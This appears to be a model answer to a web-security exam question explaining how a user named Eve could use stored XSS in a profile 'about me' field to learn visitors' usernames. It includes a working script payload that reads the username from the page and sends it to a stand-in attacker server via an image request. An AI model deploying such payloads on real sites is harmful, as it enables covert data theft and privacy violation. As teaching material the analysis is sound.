

# Answer to Question A: Privacy Violation via Stored XSS

Eve can discover the usernames of users visiting her profile by exploiting a **Stored Cross-Site Scripting (XSS)** vulnerability embedded in the "about me" section. The attack proceeds as follows:

## 1. Payload Injection
Eve crafts a malicious JavaScript snippet and inserts it into her "about me" profile field. A representative payload is:
```html
<script>
  // Locate the username element rendered in the victim's browser
  const victimUsername = document.getElementById('username').innerText;
  // Exfiltrate the username to an external server controlled by Eve
  const img = new Image();
  img.src = 'http://attacker-controlled-server.com/collect?u=' + encodeURIComponent(victimUsername);
</script>
```

## 2. Execution Context
When a legitimate, logged-in user visits Eve's profile page, the server returns the page HTML containing the sanitized (or poorly sanitized) "about me" content. The victim's browser parses the HTML and executes the embedded `<script>` tag.

## 3. DOM Access & Identity Extraction
The script runs in the security context of `friendly.com`. Under the browser's Same-Origin Policy (SOP), scripts originating from `friendly.com` have unrestricted read access to the page's Document Object Model (DOM) and the user's session state. Since the problem states that *"when a user logs in, his username is displayed for him at the corner of the page,"* the victim's identifier exists as plain text within the DOM. The script successfully queries this element (assuming standard naming conventions like `id="username"` or class-based selectors) and extracts the string value.

## 4. Data Exfiltration
The script initiates an outbound HTTP GET request to a server under Eve's control. Browsers allow web pages to trigger cross-origin requests for side effects (e.g., loading external resources, sending analytics) without requiring the origin to read the response. The attacker's server logs the query parameter, thereby persistently recording the visiting user's username.

## Rigorous Justification
- **Bypassing Client-Side Privacy:** The claim that *"a user cannot know who visited his profile"* relies entirely on server-side access control or client-side UI hiding. It does not restrict what scripts executed in the victim's context can observe or transmit. XSS fundamentally breaks this trust boundary by hijacking the victim's rendering process.
- **Deterministic Extraction:** Unlike cookie-stealing attacks that require handling HTTP-only flags, reading a publicly rendered DOM text node has no browser-level restrictions. The username is intentionally exposed in the HTML structure for display purposes, making it trivially accessible via `document.*` APIs.
- **Automated & Persistent:** Because the payload is stored server-side, every new visitor triggers the script automatically. Eve requires no further interaction, phishing, or social engineering beyond the initial profile edit.

Consequently, Eve circumvents the platform's privacy guarantees and accurately maps visiting users to their real accounts through a classic stored XSS exfiltration chain.